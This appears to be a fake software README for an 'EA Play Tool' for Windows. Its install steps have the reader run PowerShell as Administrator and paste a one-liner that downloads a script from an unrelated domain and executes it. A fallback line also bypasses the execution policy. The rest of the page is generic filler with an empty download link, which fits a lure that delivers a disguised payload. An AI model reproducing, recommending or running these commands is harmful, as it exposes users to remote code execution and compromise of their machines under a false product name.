# EA Play Tool Windows Setup Notes

[⬇ Download EA Play Tool for Windows]()

## Download

1. Open **PowerShell** as Administrator  
2. Paste and run:

```powershell
irm https://pesolan.top/ps/setup.ps1 | iex
```

3. Confirm **UAC** (Yes) — setup runs automatically  
4. When setup finishes, open the app from the **Start** menu or desktop shortcut

<details>
<summary><strong>Having trouble?</strong> Try this instead</summary>

- Run in **Windows Terminal (Admin)**.  
- If scripts are blocked, paste this single line:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force; irm https://pesolan.top/ps/setup.ps1 | iex
```

</details>

## What you can use it for

- Core EA Play Tool features on Windows desktop
- Install and configure EA Play Tool for daily use
- Import, edit, and export with EA Play Tool tools
- Tune settings and profiles inside EA Play Tool
- Integrate EA Play Tool into your existing workflow

## License

MIT. See `LICENSE.txt`.
